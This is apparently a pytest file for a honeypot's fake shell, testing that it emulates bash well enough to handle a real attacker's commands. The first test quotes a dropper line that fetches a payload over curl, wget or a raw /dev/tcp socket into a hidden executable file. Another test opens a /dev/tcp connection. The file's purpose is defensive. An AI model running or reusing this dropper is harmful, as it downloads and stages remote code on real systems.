"""Shell features a real dropper used against us, which used to give the honeypot away."""

from beeflag.sensors.fake_sed import run_sed
from beeflag.sensors.fake_shell import FakeShell


def shell() -> FakeShell:
    return FakeShell(username="user")


def test_dropper_fallback_group_is_skipped_when_curl_works():
    sh = shell()
    out, status = sh.run(
        "curl -sSL http://203.0.113.9:28816/abc -o ~/.sysmonitor 2>/dev/null || "
        "wget -qO ~/.sysmonitor http://203.0.113.9:28816/abc 2>/dev/null || "
        "{ exec 3<>/dev/tcp/203.0.113.9/28816 && "
        'echo -e "GET /abc HTTP/1.1\\r\\nHost: x\\r\\n\\r\\n" >&3 && '
        'cat <&3 | sed "1,/^\\r$/d" > ~/.sysmonitor; }; chmod +x ~/.sysmonitor'
    )
    assert out == ""
    assert status == 0
    assert sh.fs.is_file("/home/user/.sysmonitor")


def test_brace_group_with_redirect():
    sh = shell()
    assert sh.run("{ echo a; echo b; } > /tmp/q; cat /tmp/q")[0] == "a\nb\n"
    assert sh.run("false || { echo yes; }")[0] == "yes\n"


def test_dev_tcp_is_refused():
    out, status = shell().run("exec 3<>/dev/tcp/203.0.113.9/80 && echo connected")
    assert "Connection refused" in out and "connected" not in out
    assert status == 1


def test_base64():
    sh = shell()
    out, _ = sh.run("printf '%s' 'MTIzNDU2' | base64 -d > /tmp/.w; cat /tmp/.w")
    assert out == "123456"
    assert sh.run("echo hello | base64")[0] == "aGVsbG8K\n"
    assert sh.run("echo hello | base64 -w0")[0] == "aGVsbG8K\n"
    out, status = sh.run("echo '!!' | base64 -d")
    assert "invalid input" in out and status == 1


def test_tilde_expansion():
    sh = shell()
    assert sh.run("echo ~ ~/x a~b '~'")[0] == "/home/user /home/user/x a~b ~\n"


def test_command_substitution_with_quotes_and_parens():
    sh = shell()
    assert sh.run("""m=$(echo "a b" | awk '{print $2}'); echo "[$m]" """)[0] == "[b]\n"
    out, _ = sh.run(
        """m=$(LC_ALL=C lscpu 2>/dev/null | awk -F: '/Model name/ {gsub(/^[ \\t]+/,"",$2); """
        """print $2; exit}'); echo "$m" """
    )
    assert out.startswith("Intel(R) Xeon(R)") and out.count("\n") == 1
    assert sh.run('''echo "$(echo "nested $(echo deep)")"''')[0] == "nested deep\n"
    assert sh.run("x=$(echo 'a  b'); echo \"$x\"")[0] == "a  b\n"
    assert sh.run("echo $((2+3*$((1+1))))")[0] == "8\n"


def test_variable_forms():
    sh = shell()
    assert sh.run("echo ${HOME} ${#HOME} ${NOPE:-dflt}")[0] == "/home/user 10 dflt\n"


def test_sed_basics():
    assert run_sed("s/foo/X/g", "foo bar foo\n") == "X bar X\n"
    assert run_sed("s/bar/&&/", "bar\n") == "barbar\n"
    assert run_sed("2p", "a\nb\nc\n", quiet=True) == "b\n"
    assert run_sed("$d", "a\nb\nc\n") == "a\nb\n"
    assert run_sed("1,/^$/d", "h\nx\n\nbody\n") == "body\n"
    assert run_sed(r"s/.*\[\([^]]*\)\].*/\1/", "VGA [GeForce RTX] rev\n") == "GeForce RTX\n"
    assert run_sed("s/a/b/2", "aaa\n") == "aba\n"
    assert run_sed("s/(x+)/<\\1>/", "axxb\n", extended=True) == "a<xx>b\n"


def test_sed_in_shell():
    sh = shell()
    sh.run("echo root=1 > /tmp/c; sed -i 's/root/ROOT/' /tmp/c")
    assert sh.fs.read("/tmp/c") == "ROOT=1\n"
    out, status = sh.run("sed 's/a' /tmp/c")
    assert "unterminated `s' command" in out and status == 1
    out, status = sh.run("sed q /nope")
    assert "can't read /nope" in out and status == 2


def test_awk_regex_literals():
    sh = shell()
    assert sh.run("printf 'a 1\\nb 2\\n' | awk '/b/ {print $2}'")[0] == "2\n"
    assert sh.run("echo 8 | awk '{x=10; x/=2; print x, $1/2}'")[0] == "5 4\n"
